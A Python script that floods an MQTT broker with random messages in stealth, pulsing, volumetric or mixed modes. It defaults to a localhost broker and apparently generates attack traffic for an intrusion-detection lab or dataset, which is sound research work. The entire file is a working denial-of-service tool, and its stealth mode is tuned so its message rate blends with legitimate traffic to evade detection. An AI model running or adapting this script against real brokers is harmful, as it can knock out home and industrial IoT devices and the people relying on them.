import argparse
import os
import random
import string
import time
import paho.mqtt.client as mqtt

DEFAULT_BROKER = os.environ.get("MQTT_BROKER", "127.0.0.1")
DEFAULT_PORT = int(os.environ.get("MQTT_PORT", "1883"))

FLOOD_TOPICS = [
    "home/flood/attack",
    "home/flood/bot1",
    "home/flood/bot2",
]


def main():
    parser = argparse.ArgumentParser(description="Multi-mode MQTT flooding attacker (stealth, pulsing, volumetric).")
    parser.add_argument("--broker", type=str, default=DEFAULT_BROKER, help="MQTT broker host (or set MQTT_BROKER)")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help="MQTT broker port (or set MQTT_PORT)")
    parser.add_argument(
        "--mode",
        type=str,
        default="mixed",
        choices=["mixed", "stealth", "pulsing", "volumetric"],
        help="Attack traffic profile",
    )
    args = parser.parse_args()

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id="flood_attacker")
    client.connect(args.broker, args.port, 60)
    client.loop_start()

    print(f"MQTT Flooding attacker started (mode={args.mode})... Press Ctrl+C to stop.", flush=True)
    try:
        while True:
            if args.mode == "mixed":
                mode = random.choices(
                    ["stealth", "pulsing", "volumetric"],
                    weights=[0.45, 0.30, 0.25],
                )[0]
            else:
                mode = args.mode

            if mode == "stealth":
                # Low-rate / stealth flood overlapping legitimate burst rates (22-58 msg/s)
                duration = random.uniform(5.0, 9.0)
                rate = random.uniform(22.0, 58.0)
                use_multi = random.random() < 0.35
                topics = FLOOD_TOPICS if use_multi else [FLOOD_TOPICS[0]]
                end_t = time.time() + duration
                while time.time() < end_t:
                    payload = "".join(random.choices(string.ascii_letters + string.digits, k=random.randint(90, 260)))
                    client.publish(random.choice(topics), payload)
                    time.sleep(max(0.003, (1.0 / rate) * random.uniform(0.75, 1.25)))

            elif mode == "pulsing":
                # Intermittent pulsing flood (short intense bursts + brief pauses)
                duration = random.uniform(5.0, 8.0)
                end_t = time.time() + duration
                while time.time() < end_t:
                    burst_end = min(end_t, time.time() + random.uniform(0.4, 0.8))
                    while time.time() < burst_end:
                        payload = "".join(random.choices(string.ascii_letters, k=random.randint(140, 380)))
                        client.publish(FLOOD_TOPICS[0], payload)
                        time.sleep(random.uniform(0.006, 0.014))
                    time.sleep(random.uniform(0.15, 0.45))

            else:
                # High-rate volumetric MQTT flooding (120-180 msg/s)
                duration = random.uniform(5.0, 9.0)
                end_t = time.time() + duration
                while time.time() < end_t:
                    payload = "".join(random.choices(string.ascii_letters, k=random.randint(180, 480)))
                    client.publish(FLOOD_TOPICS[0], payload)
                    time.sleep(random.uniform(0.004, 0.007))

    except KeyboardInterrupt:
        print("\nFlooding attack stopped.", flush=True)
    finally:
        client.loop_stop()
        client.disconnect()


if __name__ == "__main__":
    main()
